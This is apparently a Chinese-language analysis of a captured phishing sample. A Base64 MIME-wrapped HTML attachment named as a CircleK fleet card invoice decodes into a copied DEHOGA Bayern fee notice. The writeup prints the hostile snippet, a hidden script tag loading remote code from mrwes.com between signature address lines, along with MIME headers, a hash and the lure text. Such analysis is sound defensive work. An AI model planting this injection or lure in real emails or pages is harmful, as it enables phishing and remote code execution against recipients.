# [sample] 2026-07 原始 MIME Base64 封装德语 CircleK 车队卡与 DEHOGA 协会会费通知外链投毒样本

* **攻击类型**：MIME Base64 附件封装钓鱼与外链脚本投毒（MIME-Wrapped HTML Phish）· 邮件附件名与解码正文跨场景错配 + 真实行业协会官方信函套用 + 签名栏嵌入第三方远程追踪脚本
* **活跃时间与地区**：2026-07-02 首次捕获（MalwareBazaar 在野样本，信函正文标注日期为 `07.04.2026`）· 面向德国巴伐利亚州酒店餐饮业会员（`DEHOGA Bayern e.V.`）投递，单样本原始 MIME 体积 11,065 字节
* **涉事软件与样本**：
  * 原始附件声明名：`CircleK_Fleet_Card_20250430_FACPJ982004695_.html`（MIME 头部声明 `Content-Type: application/octet-stream` 与 `Content-Transfer-Encoding: base64`）
  * 仿冒/盗用实体身份：巴伐利亚酒店与餐饮业协会 `Bayerischer Hotel- und Gaststättenverband DEHOGA Bayern e.V.`（会员编号 `1167138`、收件人称谓 `Herr Römling`、发件署名 `Bianca Riedmaier-Heinze / Assistentin Mitgliederverwaltung`、官方域名 `www.dehoga-bayern.de`）
  * 恶意外部脚本域：`https://mrwes.com/?u=6hnlwo7tmrfhs5k6gtor6yy`（嵌入于署名地址 `Prinz-Ludwig-Palais` 之后）
  * 内嵌邮件图片 CID：`cid:20260407130412275825210654`
  * 样本 SHA-256：`01bba66a32b0e4d4a09adb4c12336b234fe9d44a8858d9e3dd76c289089d78ad`
  * 本地样本总库路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/MIME-Base64-InvoicePhish_01bba66a32b0_01bba66a32b0e4d4a09adb4c12336b234fe9d44a8858d9e3dd76c289089d78ad.zip` 与 `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/MIME-Base64-InvoicePhish_01bba66a32b0e4d4.html`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：MIME 通用二进制流封装与“车队油卡”文件名诱饵投递

* **行为序列与强迫交互**：
  1. 攻击者未直接发送明文 HTML 页面，而是以原始 MIME 附件块形式投递（文件头以 `Content-Type: application/octet-stream`、`Content-Transfer-Encoding: base64` 及 `Content-Disposition: attachment` 声明），绕过直接扫描 HTML 标签或关键字的传统邮件安全网关。
  2. 附件名伪装为知名能源与车队卡品牌账单 `CircleK_Fleet_Card_20250430_FACPJ982004695_.html`，诱导企业财务或行政人员下载并在浏览器中打开。
* **真实诱骗原话 / 界面文案**：本阶段为 MIME 附件封装文件名诱饵，可见附件名称为 `CircleK_Fleet_Card_20250430_FACPJ982004695_.html`。

#### 阶段 2：Base64 解码呈现高逼真 DEHOGA Bayern 协会会费通知信函

* **行为序列与强迫交互**：
  1. 附件解码后的 HTML 正文与文件名“CircleK 车队卡”完全无关，而是完整复用了德国巴伐利亚酒店与餐饮业协会（`DEHOGA Bayern e.V.`）的官方德语会费通知（`Beitragsbescheid`）模板。
  2. 信函内包含真实感极强的会员编号 `1167138`、收件人姓氏 `Herr Römling`、看似反诈的“安全提示（`Sicherheitshinweis`）”以及底部 GDPR 隐私声明与真实官方网址 `https://www.dehoga-bayern.de/`，以此消弭受害者戒心。
* **真实诱骗原话 / 界面文案**：

> **【Base64 解码后的德语官方信函正文】**
> * `"Ihre Mitgliedsnummer: 1167138"`（您的会员编号：1167138）
> * `"Sehr geehrter Herr Römling, heute erhalten Sie Ihren Beitragsbescheid vom 07.04.2026 im PDF-Format."`（尊敬的 Römling 先生，今日您收到 2026 年 4 月 7 日的 PDF 格式会费通知单。）
> * `"Bitte nicht überweisen!"`（请勿自行转账！）
> * `"Sicherheitshinweis: Sie können schnell und einfach erkennen, dass es sich um einen echten Beitragsbescheid vom DEHOGA Bayern e.V. handelt: - Unsere E-Mail enthält immer Ihre Mitgliedsnummer beim DEHOGA"`（安全提示：您可以快速简单地识别这是一份来自 DEHOGA Bayern e.V. 的真实会费通知：— 我们的电子邮件始终包含您的 DEHOGA 会员编号）
> * `"Mit herzlichen Grüßen / Bianca Riedmaier-Heinze / Assistentin Mitgliederverwaltung / Bayerischer Hotel- und Gaststättenverband DEHOGA Bayern e.V., Prinz-Ludwig-Palais, Türkenstr. 7, 80333 München"`（谨致问候 / Bianca Riedmaier-Heinze / 会员管理助理 / 巴伐利亚酒店与餐饮业协会 DEHOGA Bayern e.V.，慕尼黑 Türkenstr. 7 号 Prinz-Ludwig-Palais）

![阶段 2 实景（本机实拍）：解码后脱机渲染的白色德语会费通知页，左侧清晰可见 Ihre Mitgliedsnummer: 1167138、Sehr geehrter Herr Römling、PDF-Format、Bitte nicht überweisen!、Sicherheitshinweis 与 DEHOGA Bayern e.V. 署名，原邮件 CID 图片因脱机呈破损框，外链脚本在脱机环境下未加载](../../assets/samples/web/01bba66a32b0_offline_browser.png)

#### 阶段 3：署名栏隐蔽注入外部远程脚本触发二阶段加载

* **行为序列与强迫交互**：
  1. 在官方署名地址 `Prinz-Ludwig-Palais` 与 `Türkenstr. 7` 之间的 HTML 标签间隙，攻击者隐蔽插入了一段外部脚本标签 `<script src="https://mrwes.com/?u=6hnlwo7tmrfhs5k6gtor6yy"></script>`（携带 23 位特定受害者追踪参数 `6hnlwo7tmrfhs5k6gtor6yy`）。
  2. 当受害者在联网浏览器中打开该解码后的 HTML 附件时，浏览器在渲染看似无害的协会通知的同时自动向 `mrwes.com` 请求并执行远程脚本载荷（因远程服务端二阶段响应未随本地离线样本落盘，具体后续弹窗或凭据采集页取决于服务端下发内容）。
* **真实诱骗原话 / 界面文案**：本阶段为署名区域隐藏 `<script>` 静默外联加载动作，无独立新增前端文本。

---

### 真实样本静态逆向与代码对抗特征

* **MIME 头部封装与 Base64 解码后的签名栏外联脚本注入代码**（摘自本地样本 `MIME-Base64-InvoicePhish_01bba66a32b0e4d4.html` 及其 Base64 解码正文）：
  * 外层通过 `application/octet-stream` + `base64` 包裹 HTML 正文，使静态正文仅以 ASCII `Content-` 开头；解码后的 HTML 则利用被盗用的官方邮件格式作为视觉掩护，将恶意外部 `<script>` 精准隐藏在地址排版节点之间：

```text
Content-Type: application/octet-stream;
	name="CircleK_Fleet_Card_20250430_FACPJ982004695_.html"
Content-Transfer-Encoding: base64
Content-Disposition: attachment;
	filename="CircleK_Fleet_Card_20250430_FACPJ982004695_.html"
```

```html
<!-- Base64 解码后的署名地址与隐蔽外联脚本注入点 -->
<span style="font-family:Arial;font-size:10pt;font-weight:bold;">Prinz-Ludwig-Palais</span>
<script src="https://mrwes.com/?u=6hnlwo7tmrfhs5k6gtor6yy"></script>
<span style="font-family:Arial;font-size:10pt;font-weight:bold;">Türkenstr. 7<br>80333 München</span>
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：无（本档案基于本地捕获在野恶意样本 MIME 原文、Base64 解码全文与脱机渲染取证撰写）。
* **真实下载样本**：
  * MalwareBazaar 在野样本池捕获实样 | SHA-256：`01bba66a32b0e4d4a09adb4c12336b234fe9d44a8858d9e3dd76c289089d78ad`
  * 本地样本总库归档：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/MIME-Base64-InvoicePhish_01bba66a32b0_01bba66a32b0e4d4a09adb4c12336b234fe9d44a8858d9e3dd76c289089d78ad.zip`
  * 本地样本总库载荷：[MIME-Base64-InvoicePhish_01bba66a32b0e4d4.html](file:///C:/my_huawei/端安全检测智能体/样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/MIME-Base64-InvoicePhish_01bba66a32b0e4d4.html)
